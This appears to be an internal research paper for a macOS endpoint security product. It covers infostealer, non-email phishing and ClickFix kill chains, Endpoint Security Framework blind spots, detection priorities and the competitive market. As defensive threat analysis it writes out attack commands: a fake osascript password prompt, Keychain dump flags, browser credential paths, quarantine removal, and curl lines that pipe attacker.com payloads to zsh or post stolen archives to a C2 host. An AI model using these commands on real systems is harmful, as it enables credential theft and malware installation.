# AMOSKYS: The macOS Threat Landscape Bible
## Kill Chains, Blind Spots & Detection Architecture

**Version 1.0 | March 2026**  
**Classification:** Internal — Pre-Product Research

---

## Overview

This document maps the precise technical mechanics of how attackers compromise macOS endpoints in 2023–2026. It goes beyond cataloging threats to dissect the exact kill chains, API calls, file paths, and system behaviors that make each attack possible. The purpose is to identify the specific instrumentation points where AMOSKYS must intercept to provide coverage that no existing tool delivers.

### Central Finding

macOS security blind spots are not bugs or oversights — they are structural consequences of Apple's architectural decisions:

- The Endpoint Security Framework cannot see AppleScript content
- Process trees are unreliable because XPC breaks parent attribution
- The Unified Log is a firehose with no security structure

These are permanent constraints that every macOS security tool must work within, and most fail to adequately address.

### AMOSKYS Opportunity

AMOSKYS exists at the intersection of three structural gaps:

1. **Absence of script content inspection on macOS** — No equivalent to Windows AMSI
2. **Zero security scanning for links delivered outside email** — 34%+ of phishing avoids traditional email channels
3. **Inability to correlate cross-application attack chains** — From message receipt through credential exfiltration

No existing commercial or open-source tool adequately addresses all three.

---

## Part 1: How Attackers Actually Attack macOS

### 1.1 The Infostealer Kill Chain (AMOS / Poseidon / Banshee)

Infostealers are the dominant macOS threat. AMOS (Atomic macOS Stealer) is the template. The kill chain has seven stages, each exploiting a specific macOS behavior.

#### Stage 1: Distribution via Malvertising

Attackers purchase Google Ads for popular software (Arc Browser, Tor Browser, DeepSeek, Photoshop). The ad links to a convincing clone site hosting a `.dmg` file.

Distribution vectors include:
- `.dmg` delivered over HTTPS from legitimate hosting (Cloudflare Pages, Azure Blob Storage, Firebase Hosting)
- Trojanized Homebrew cask packages
- Cracked software on torrent sites
- Since September 2025: OpenClaw AI agent skills

#### Stage 2: DMG Mount and Gatekeeper Interaction

When the user double-clicks the `.dmg`, macOS mounts it as a virtual disk. The mounted volume contains an `.app` bundle with the `com.apple.quarantine` extended attribute (applied because it was downloaded from the internet).

**Pre-Sequoia (before September 2024):**
- Users could right-click and select "Open" to bypass Gatekeeper's first-run check
- This was the primary infection vector for 95% of stealer detections in 2024 (Red Canary)

**Post-Sequoia:**
- Apple removed the right-click bypass
- Attackers adapted with ClickFix techniques: instructing users to drag the `.app` to Terminal or paste commands directly

**Alternative Gatekeeper Bypasses:**
- `xattr -d com.apple.quarantine` — Remove quarantine flag entirely
- Extract via command-line tools (`unzip`, `tar`) — Do not propagate quarantine attributes
- AppleDouble symlink trick — Hidden dot-prefixed file without quarantine symlinked to visible payload

#### Stage 3: The Fake Password Dialog (osascript)

This is the **pivotal stage** and the most important detection opportunity. Every major macOS stealer uses the same technique:

```applescript
osascript -e 'display dialog "macOS needs your password\n  to continue" default answer "" with hidden answer\n  buttons {"Continue"} default button 1 with icon caution'
```

**What happens:**
- `osascript` binary invokes the AppleScript runtime
- `display dialog` command creates a native macOS modal window with masked password input
- The dialog is visually indistinguishable from a legitimate macOS authentication prompt
- User enters password → string returned to calling process's stdout
- Malware captures and uses immediately for privilege escalation via `sudo -S` (piped to stdin) and Keychain access via `security` CLI

**Critical Blind Spot:**
The Endpoint Security Framework fires `ES_EVENT_TYPE_NOTIFY_EXEC` when osascript launches, but the script content passed via `-e` is truncated or absent in the event data. There is no macOS equivalent to Windows AMSI that would allow inspection of the script before execution.

#### Stage 4: Credential and Data Harvesting

With the user's password captured, the stealer accesses:

| Target | File Path | Method |
|--------|-----------|--------|
| Keychain passwords | `~/Library/Keychains/login.keychain-db` | `security find-generic-password` / `find-internet-password` with `-wa` flag |
| Chrome passwords | `~/Library/Application Support/Google/Chrome/Default/Login Data` | SQLite database; decryption key from Keychain (Chrome Safe Storage) |
| Chrome cookies | `~/Library/Application Support/Google/Chrome/Default/Cookies` | SQLite database; session cookies enable MFA bypass |
| Safari history | `~/Library/Safari/History.db` | SQLite; requires TCC Full Disk Access or user consent |
| Firefox logins | `~/Library/Application Support/Firefox/Profiles/*/logins.json` | JSON + key4.db for decryption |
| SSH keys | `~/.ssh/id_rsa`, `id_ed25519` | Direct file copy |
| Crypto wallets | `~/Library/Application Support/Exodus/exodus/seed.seco` | Encrypted seed phrase; decryptable with master password |
| Desktop/Documents | `~/Desktop/*`, `~/Documents/*` | Bulk file enumeration and copy |

#### Stage 5: Data Packaging and Exfiltration

All stolen data is compressed into a single ZIP archive using the macOS-native `ditto` command:

```bash
ditto -c -k --sequesterRsrc [source_directory] /tmp/out.zip
```

The archive is exfiltrated via HTTP POST using `curl`:

```bash
curl -X POST -H "BuildID: [unique_id]" -F "file=@/tmp/out.zip" http://[C2]/contact
```

**Key points:**
- `BuildID` header uniquely identifies the infected machine
- C2 servers typically use bulletproof hosting or compromised infrastructure
- Communication uses standard HTTP/HTTPS on ports 80/443, making it indistinguishable from legitimate traffic

#### Stage 6: Kill Chain Visibility

| Stage | macOS API/Behavior | ES Framework Visibility | Detection Possible? |
|-------|-------------------|------------------------|---------------------|
| 1. DMG Download | NSURLSession / Safari download | `ES_EVENT_TYPE_NOTIFY_CREATE` (file) | ✓ Yes — file creation with quarantine |
| 2. DMG Mount | DiskArbitration framework | `ES_EVENT_TYPE_NOTIFY_MOUNT` | ✓ Yes — DMG mount event |
| 3. Gatekeeper bypass | `xattr -d com.apple.quarantine` | `ES_EVENT_TYPE_NOTIFY_DELETEEXTATTR` | ✓ Yes — quarantine removal |
| 4. osascript dialog | NSAppleScript / `osascript -e` | `ES_EVENT_TYPE_NOTIFY_EXEC` (truncated args) | ⚠ Partial — process seen, content invisible |
| 5. Keychain access | `security` CLI / `SecItemCopyMatching` | `ES_EVENT_TYPE_NOTIFY_EXEC` | ✓ Yes — security CLI with -wa flag |
| 6. Browser DB read | SQLite3 file read | `ES_EVENT_TYPE_NOTIFY_OPEN` | ✓ Yes — sensitive path access |
| 7. Data compression | `ditto -c -k` | `ES_EVENT_TYPE_NOTIFY_EXEC` | ✓ Yes — archive creation in /tmp |
| 8. Exfiltration | `curl POST to C2` | `ES_EVENT_TYPE_NOTIFY_SOCKET_CONNECT` | ✓ Yes — outbound connection |

---

### 1.2 The Non-Email Phishing Kill Chain

When a malicious link arrives via email, it passes through:
- SPF/DKIM/DMARC authentication
- Email gateway scanning (Proofpoint, Mimecast)
- URL rewriting with time-of-click verification (Microsoft Safe Links)
- Web proxy inspection
- DNS filtering

When that **identical link arrives via iMessage, WhatsApp, Teams, Slack, Discord, LinkedIn, or QR code**, it passes through **none of these defenses**.

#### The Technical Path: iMessage Link to Credential Theft

1. User taps link in iMessage
2. Messages app calls `NSWorkspace.open(_:)` → invokes Launch Services
3. Launch Services consults URL scheme handler registry → determines default browser
4. URL passed directly to Safari (or Chrome) with **zero intermediate security scanning**
5. No TCC permission required for URL opening (by design)
6. **No hook point in the Launch Services pipeline** where third-party security tool can inspect URL

The browser loads the page. If it's a credential phishing page hosted on legitimate infrastructure (Azure Blob Storage, Cloudflare Pages, Firebase), domain-based blocking is ineffective.

**Why Cloud Sandboxing Cannot Close This Gap:**

Sandbox evasion is the 4th most common ATT&CK technique (Picus Security Red Report 2026). Malware like Beep uses 17 distinct evasion techniques:
- Sleep calls delaying execution for hours
- Anti-VM checks for mouse movement, screen resolution, CPU core count, fan presence
- Geofencing serving benign content to security researcher IP ranges
- CAPTCHA-gated pages requiring human interaction

Deferred detonation attacks use URLs that are benign at delivery time and malicious hours later. Even Microsoft Safe Links only works within the Microsoft email ecosystem and adds 200–500ms latency per click.

#### Security Scanning Gap by Channel

| Channel | Security Scanning | Click-Through Rate | Annual Losses (US) |
|---------|-------------------|--------------------|--------------------|
| Email | Multi-layer (SPF/DKIM/DMARC + gateway + Safe Links + proxy + DNS) | 2–4% | Part of $12.5B BEC losses |
| SMS/iMessage | None | 19–36% | $470M (2024, 5x vs 2020) |
| Microsoft Teams | None inline for DMs | Not publicly measured | 40 orgs compromised by APT29 in Aug 2023 |
| Discord | None (CDN abused for malware hosting) | Not publicly measured | 27+ malware families hosted on Discord CDN |
| QR codes | None (camera app has no URL scanner) | 587% surge in 2023 | Not separately measured |
| LinkedIn DMs | Basic URL reputation only | Not publicly measured | Primary vector for NK IT worker social engineering |

---

### 1.3 The ClickFix / Paste-and-Run Kill Chain

ClickFix attacks became the dominant macOS stealer delivery mechanism after Apple removed the right-click Gatekeeper bypass in macOS Sequoia (September 2024). The technique exploits human compliance rather than software vulnerabilities.

#### The Exact Mechanism

1. User visits compromised or phishing website (often via non-email channel)
2. Page displays fake CAPTCHA, security verification, or error message
3. Button labeled "Verify" or "Fix" instructs user to perform action
4. **JavaScript silently copies malicious command to system clipboard** using `navigator.clipboard.writeText()`
5. Page displays instructions: "Open Terminal (Command+Space, type Terminal), then paste (Command+V) and press Enter"

**Typical commands:**

```bash
curl -s https://attacker.com/payload.sh | zsh
echo 'base64_encoded_payload' | base64 -d | zsh
eval "$(curl -s https://attacker.com/obfuscated.sh)"
```

The command downloads and executes a shell script that installs the stealer payload.

#### Why This Is Nearly Undetectable

**Clipboard is invisible:**
- NSPasteboard API calls generate no Endpoint Security events
- No ES event type for clipboard read/write operations
- Security tool cannot see that a webpage wrote a command to clipboard

**Terminal execution is legitimate:**
- Developers paste commands into Terminal hundreds of times daily
- `curl | sh` is a standard installation pattern for Homebrew, Rust, nvm, etc.
- No static rule can distinguish malicious from legitimate use without source context

**No cross-app correlation:**
Would need to connect:
- User visited webpage in Safari → JavaScript wrote to clipboard → user opened Terminal → pasted content matches clipboard write → curl connects to same domain as webpage
- No current tool performs this correlation on macOS

---

### 1.4 Living-off-the-Land on macOS

84% of high-severity cyberattacks in 2025 exploited legitimate system tools. On macOS, the LotL toolkit centers on a small set of built-in binaries that every stealer and APT uses:

| Binary | Legitimate Use | Malicious Use | ATT&CK ID |
|--------|---|---|---|
| `osascript` | macOS automation, Shortcuts | Fake password dialogs, credential harvesting, file manipulation | T1059.002 |
| `curl` | Download files, API testing | Payload download, C2 communication, data exfiltration | T1105 |
| `security` | Keychain management | Extract stored passwords (-wa flag), dump certificates | T1555.001 |
| `ditto` | File copy with metadata | Archive stolen data for exfiltration | T1560.001 |
| `xattr` | Extended attribute management | Remove quarantine flag to bypass Gatekeeper | T1553.001 |
| `bash`/`zsh` | Shell scripting | Post-exploitation automation, payload execution | T1059.004 |
| `open` | Launch applications/URLs | Open malicious files bypassing GUI protections | T1204.002 |
| `sysctl` | System configuration | VM detection, environment fingerprinting | T1082 |
| `dscl` | Directory Services management | User enumeration, account manipulation | T1087.001 |
| `launchctl` | Service management | Install persistence via LaunchAgents/Daemons | T1543.004 |

**The fundamental detection challenge:** Behavioral rules for these binaries generate catastrophic false positive rates. One study found 99.7% false positive rates in industrial environments when monitoring legitimate system tools for suspicious behavior. The only viable approach is contextual behavioral baselining — learning what is normal for each user and device, then detecting deviations.

---

## Part 2: Where Blind Spots Structurally Originate

The macOS security blind spots are not implementation failures by Apple or by EDR vendors. They are architectural consequences of design decisions that prioritize stability, privacy, and user experience.

### 2.1 The Endpoint Security Framework Constraint

When Apple deprecated kernel extensions (kexts) starting in macOS 10.15 Catalina, all third-party security tools were forced into user-space System Extensions using the Endpoint Security (ES) Framework. This improved OS stability but eliminated kernel-level visibility.

#### Silent Event Drops

The ES Framework client has an internal event queue with undocumented capacity limits. When the queue fills — which happens during:
- Large file operations
- Process creation bursts
- Legitimate build processes

**Events are silently dropped.** There is no error callback, no log entry, no exception.

The kernel attaches sequence numbers to events, so a security tool can detect gaps by monitoring sequence continuity. But this only tells you events were lost, not which events were lost.

**Attacker exploitation:** Deliberately trigger high system activity (simple fork bomb or recursive file creation) to cause event drops that mask their actual attack.

#### The PPID Attribution Problem

When a process is spawned via XPC (the standard macOS inter-process communication mechanism), the reported Parent Process ID does not point to the actual parent application. Instead, it points to `launchd` (PID 1) or `runningboardd`.

**Example:** Chrome spawns a download helper via XPC. The helper executes a malicious binary. The ES event reports the malicious binary's parent as `launchd`, not Chrome.

The behavioral correlation that would flag "browser spawned suspicious executable" is broken.

Tools like TrueTree and launchdXPC attempted to solve this but failed with the introduction of `runningboardd` in newer macOS versions.

#### What the ES Framework Cannot See

| Invisible Activity | Why It Matters | Technical Reason |
|-------------------|---|---|
| AppleScript content | Primary stealer attack vector uses osascript | Script is interpreted in-process; no syscall exposes source code to ES |
| NSPasteboard clipboard operations | ClickFix attacks write commands to clipboard | Clipboard is an AppKit API; no kernel-level hook exists in ES |
| Keychain item content | Stealers extract all stored passwords | SecItemCopyMatching is a Security framework API, not a file read |
| Internal process memory | Stealers operate entirely in-memory | ES monitors system calls, not memory content |
| XPC message content | Malware communicates via XPC to evade process monitoring | XPC messages are structured data, not files or processes |

---

### 2.2 The AppleScript Inspection Gap

Windows provides AMSI (Antimalware Scan Interface), which allows security tools to inspect PowerShell, VBScript, JScript, and other script content before execution. macOS has no equivalent for AppleScript.

When `osascript` runs, the ES Framework fires `ES_EVENT_TYPE_NOTIFY_EXEC` with:
- Process path: `/usr/bin/osascript`
- Command-line arguments: Often truncated or absent

Even when full arguments are captured, they only contain top-level script text. Scripts that:
- Load additional code from files
- Use `osascript -l JavaScript` for JXA (JavaScript for Automation)
- Leverage AppleScript libraries

...are invisible.

#### The AEMonitor Breakthrough (February 2026)

Security researcher pberba discovered a partial workaround: subscribe to the `com.apple.appleevents` subsystem in Unified Logs at debug level.

**With persistent debug logging, this subsystem exposes:**
- The Apple Events that osascript sends to other applications
- The actual IPC operations
- Behavioral visibility (what the script did) even though content visibility (what the script says) remains limited

**Caveats:**
- Debug-level persistent logging generates substantial log volume
- Requires security tool to process Unified Log data in real time
- Most current tools do not do this

This provides behavioral equivalence to AMSI: seeing what the script does rather than what it says.

---

### 2.3 The Unified Log Problem

The macOS Unified Log is simultaneously the most comprehensive and least usable security telemetry source on the platform.

**Technical constraints:**
- Stores all system logs in compressed binary `.tracev3` format
- Cannot be processed with standard Unix tools (`grep`, `sed`, `awk`)
- Reading requires `log` CLI tool or Apple's `OSLog` API
- Generates **18–50 million entries per day**
- No standardized schema for security events
- Different subsystems log in different formats
- Critical security data (TCC decisions, Keychain access, AppleScript operations) scattered across dozens of subsystems

**Privacy constraints:**
- Starting with macOS 26 Tahoe, NSLog entries are private/redacted by default
- Accessing sensitive fields requires Apple-signed entitlements
- Third-party developers cannot obtain these entitlements

#### The Practical Consequence

The Unified Log contains enormous security value that is nearly inaccessible. A security tool must:
1. Subscribe to specific subsystems
2. Parse binary data in real time
3. Maintain its own correlation engine
4. Handle volume at scale — all from user space

This is why most EDR vendors rely exclusively on the ES Framework and ignore Unified Logs entirely, missing the AppleScript visibility that AEMonitor demonstrates is technically possible.

---

### 2.4 The TCC Bypass Cycle

Transparency, Consent, and Control (TCC) is macOS's permission system governing access to sensitive resources:
- Camera, microphone
- Screen recording
- Full Disk Access
- Contacts

**Database locations:**
- `/Library/Application Support/com.apple.TCC/TCC.db` (system-wide, SIP-protected)
- `~/Library/Application Support/com.apple.TCC/TCC.db` (per-user)

#### The Bypass Pattern (2020–2025)

Between 2020 and 2025, at least **11 CVEs documented TCC bypass vulnerabilities**. The pattern is consistent:
1. Researchers find way to grant TCC permissions without user consent
2. Apple patches it
3. New bypasses emerge

**Notable examples:**
- **CVE-2025-43530** — AppleEvent injection to override consent requirements
- **CVE-2025-31199** — Spotlight plugin abuse to access Apple Intelligence data without TCC prompt
- **CVE-2025-8672** — GIMP's bundled Python interpreter inheriting the application's TCC permissions

#### The Architectural Pattern

The recurring pattern of bundled interpreter inheritance means that **any application with broad TCC permissions that bundles a scripting runtime** (Python, Ruby, Perl, Node) creates a TCC bypass vector.

**This is an architectural pattern, not a one-time bug.**

---

## Part 3: What AMOSKYS Must See

Based on the kill chain analysis and blind spot mapping, these are the specific detection capabilities AMOSKYS must implement to provide coverage that no existing tool delivers.

### 3.1 Priority 1: AppleScript Behavioral Analysis

Every macOS stealer uses osascript for credential harvesting. This is the **single highest-impact detection capability**.

**Implementation path** (using the AEMonitor approach):
1. Subscribe to `com.apple.appleevents` Unified Log subsystem at debug level
2. Stream and parse Apple Events in real time
3. Detect behavioral patterns associated with credential theft:
   - `display dialog` with hidden answer
   - File operations on sensitive paths
   - Clipboard manipulation
4. Correlate with `ES_EVENT_TYPE_NOTIFY_EXEC` to link osascript process to its behavioral impact

**Coverage:** Behavioral equivalence to AMSI. See what the script does rather than what it says. Combined with argument inspection from ES EXEC events, covers vast majority of stealer credential harvesting.

---

### 3.2 Priority 2: Cross-Application Link Provenance

The ability to trace a link from its delivery channel through browser navigation to endpoint compromise is AMOSKYS's most differentiating capability. **No current tool does this.**

**Implementation:**
1. Monitor `ES_EVENT_TYPE_NOTIFY_EXEC` when Safari or Chrome launches with URL argument
2. Correlate browser launch with process that triggered it (Messages, Teams, Slack) via `ES_EVENT_TYPE_NOTIFY_XPC_CONNECT`
3. Track `ES_EVENT_TYPE_NOTIFY_CREATE` for any files downloaded during browser session
4. Connect download to subsequent `ES_EVENT_TYPE_NOTIFY_EXEC` of downloaded file

**Result:** Complete provenance chain:
```
link received in iMessage 
  → Safari opened 
  → .dmg downloaded 
  → .app executed 
  → osascript launched 
  → credentials exfiltrated
```

This makes each individual event dramatically more suspicious than it appears in isolation.

---

### 3.3 Priority 3: Outgoing Connection Behavioral Analysis

Apple's built-in firewall only blocks incoming connections. LuLu (Objective-See) provides outgoing connection blocking but uses simple allow/block rules. AMOSKYS must implement behavioral C2 detection using `ES_EVENT_TYPE_NOTIFY_SOCKET_CONNECT`:

1. **Connection beaconing analysis** — Regularity of interval, jitter patterns
2. **TLS fingerprinting** — JA3/JA4 hashes for unusual client signatures
3. **Process context correlation** — Unsigned binary connecting to never-before-seen domain
4. **Temporal anomaly detection** — Connections at unusual times from unusual processes
5. **Exfiltration volume monitoring** — Large POST requests from non-browser processes

---

### 3.4 Priority 4: Persistence Monitoring with Behavioral Baselines

macOS persistence locations include:
- LaunchAgents
- LaunchDaemons
- Login items
- Cron jobs
- zshrc/bashrc modifications
- Authorization Plugins

Current tools monitor these locations for changes. AMOSKYS must establish behavioral baselines:
- What persistence items are normal
- What modification patterns are expected (Homebrew updates, application installations)
- What deviates from the baseline

**Example:** A new LaunchAgent installed at 2 AM by an unsigned binary that was downloaded from a never-before-seen domain is qualitatively different from a LaunchAgent updated by a signed Homebrew formula during a routine `brew upgrade`.

---

### 3.5 Priority 5: Gatekeeper and Quarantine Integrity

1. Monitor `ES_EVENT_TYPE_NOTIFY_DELETEEXTATTR` for any removal of `com.apple.quarantine`
2. Correlate with the process performing removal:
   - User via Finder? (legitimate)
   - Script via `xattr -d`? (suspicious)
3. Track files that bypass quarantine entirely (extracted via CLI, transferred via AirDrop)
4. Monitor for `com.apple.provenance` attribute modifications
5. Detect modifications to ExecPolicy database
6. Alert on any executable that runs without ever having had a quarantine attribute — indicates:
   - Extracted via CLI
   - Transferred via AirDrop
   - Quarantine attribute stripped

---

## Part 4: Competitive Landscape

The endpoint security market is segmented across categories that rarely overlap. No single vendor covers macOS endpoint security, non-email channel protection, browser isolation, network detection, and AI-driven behavioral analysis simultaneously.

### 4.1 Direct Competitors

| Vendor | macOS Approach | Strengths | Weaknesses | Pricing |
|--------|---|---|---|---|
| **CrowdStrike Falcon** | Windows-first, ported to macOS | Market leader; 100-min breakout SLA; strong Windows EDR | Did not participate in 2024 MITRE macOS eval; macOS agent weaker | $60–185/endpoint/yr |
| **SentinelOne Singularity** | Windows-first, ported to macOS | 100% MITRE 2024 detection; strong automated response | macOS agent resource-heavy; BYOI attack exploited own installer | $70–230/endpoint/yr |
| **Jamf Protect** | macOS-native (ES API) | Only truly macOS-native commercial EDR; same-day Apple OS support | Apple-only (no Windows/Linux); no cross-platform correlation | $72–164/device/yr |
| **Microsoft Defender for Endpoint** | Cross-platform | 100% MITRE 2024 macOS detection; included with M365 E5 | E5 required for full EDR ($57/user/mo); Plan 1 lacks EDR | $0 (E5) or $34K+/yr for 50 users |
| **Palo Alto Cortex XDR** | Cross-platform | 100% MITRE 2024 across all platforms; zero false positives | Complex deployment; premium pricing; requires Palo Alto ecosystem | Custom pricing |

### 4.2 Open-Source Alternatives

| Tool | Capabilities | What It Lacks |
|------|---|---|
| **Wazuh** | Unified XDR/SIEM; macOS agent; 100K+ orgs | Rule-based only; no AI/ML; complex configuration; no behavioral baselines |
| **Objective-See Tools** | LuLu (firewall), BlockBlock (persistence), KnockKnock (startup items), RansomWhere | No centralized management; no automated response; individual tools, not platform |
| **OSQuery** | SQL-based endpoint querying; powerful forensics | Zero prevention; zero detection alerts; zero response capability |
| **Velociraptor** | Excellent forensics and threat hunting | Not real-time prevention; investigation tool only |
| **Elastic Security** | Free SIEM; detection rules; macOS support | Advanced ML requires paid tier; macOS rules still maturing |

### 4.3 Displaced Customer Bases (Immediate Opportunity)

Three vendor collapses have created displaced customer bases actively seeking alternatives:

- **Cybereason:** Valuation collapsed 90% from $3.3B to ~$300M, culminating in LevelBlue's acquisition (November 2025)
- **VMware Carbon Black:** Declared noncore by Broadcom 15 days after $69B VMware acquisition; market share declining from 3.9% to 3.2%
- **Cylance:** Sold by BlackBerry to Arctic Wolf after years of underinvestment

**Combined impact:** Tens of thousands of organizations need to migrate to a new endpoint security platform within 12–24 months.

---

## Part 5: AMOSKYS Strategic Positioning

### 5.1 The Three-Gap Thesis

AMOSKYS is positioned at the intersection of three structural gaps that no single existing tool addresses:

**1. The macOS Visibility Deficit**
- Current EDR tools are Windows-first ports
- They lack AppleScript inspection, reliable process tree construction, Unified Log integration
- AMOSKYS is built on macOS, for macOS, using Apple's own security frameworks and hardware

**2. The Non-Email Phishing Blind Spot**
- 34%+ of phishing now arrives outside email, through channels with zero inline security scanning
- AMOSKYS provides cross-application link provenance tracking that follows threats from messaging apps through browsers to endpoint compromise

**3. The Accessibility Wall**
- Enterprise EDR costs $60–185/endpoint/year, locking out SMBs and startups
- AMOSKYS is open-source with optional premium features, making enterprise-grade behavioral security accessible to every organization

---

### 5.2 Positioning Anchors

- **"Built for macOS, not ported to it"** — Directly challenges CrowdStrike and SentinelOne's Windows-first approach

- **"Security beyond email"** — Addresses the channel gap that Proofpoint and Mimecast cannot cover

- **"Neural-native detection"** — Leverages Apple Silicon's Neural Engine for on-device ML inference, differentiating from cloud-dependent competitors

- **"Enterprise detection at open-source prices"** — Positions against the $60–185/endpoint/year commercial pricing wall

---

### 5.3 Where to Compete First

The highest-impact, lowest-competition positioning is **macOS infostealer detection with cross-channel link provenance**.

**Why this wins:**
- Attacker activity is highest (400% growth)
- Defender coverage is lowest (5% for non-email phishing)
- No existing tool provides adequate protection
- Win this category first, establish authority, then expand to Windows/Linux and broader enterprise capabilities

---

## Sources and References

This document draws on primary research from the following sources, verified as of March 2026:

### Threat Intelligence Reports
- Verizon 2025 Data Breach Investigations Report (DBIR)
- CrowdStrike 2025 Global Threat Report
- IBM X-Force 2024 Cost of a Data Breach Report
- Picus Security Red Report 2026
- Red Canary 2024 Threat Detection Report
- Chainalysis 2024 Crypto Crime Report

### macOS Security Research
- AEMonitor: Monitoring Apple Events for Malware Analysis (pberba, February 2026)
- ESFang: Exploring the macOS Endpoint Security Framework (WithSecure Labs)
- Malet + Katalina: macOS Malware Dataset (Black Hat Europe 2025)
- Patrick Wardle / Objective-See macOS security research corpus
- Red Canary Mac Monitor architecture documentation
- Elastic Security macOS System Extension series (Parts 1–3)

### Vendor Evaluations
- MITRE ATT&CK Evaluations 2024 (Enterprise, including first macOS scenarios)
- Gartner Magic Quadrant for Endpoint Protection Platforms 2024

### Government Advisories
- CISA Advisory AA23-144A (Volt Typhoon)
- CISA Advisory AA24-038A (PRC State-Sponsored Living off the Land)
- CISA/NSA/FBI Joint Advisory on Fast-Flux DNS (April 2025)

### CVE Database
- CVE-2021-30860 (FORCEDENTRY)
- CVE-2022-42821 (Achilles)
- CVE-2023-34362 (MOVEit)
- CVE-2024-3094 (XZ Utils)
- CVE-2024-40774 (TCC code-signing downgrade)
- CVE-2025-24201, CVE-2025-43529, CVE-2025-43530, CVE-2025-31199, CVE-2025-8672

---

**Document Version:** 1.0  
**Last Updated:** March 2026  
**Classification:** Internal — Pre-Product Research
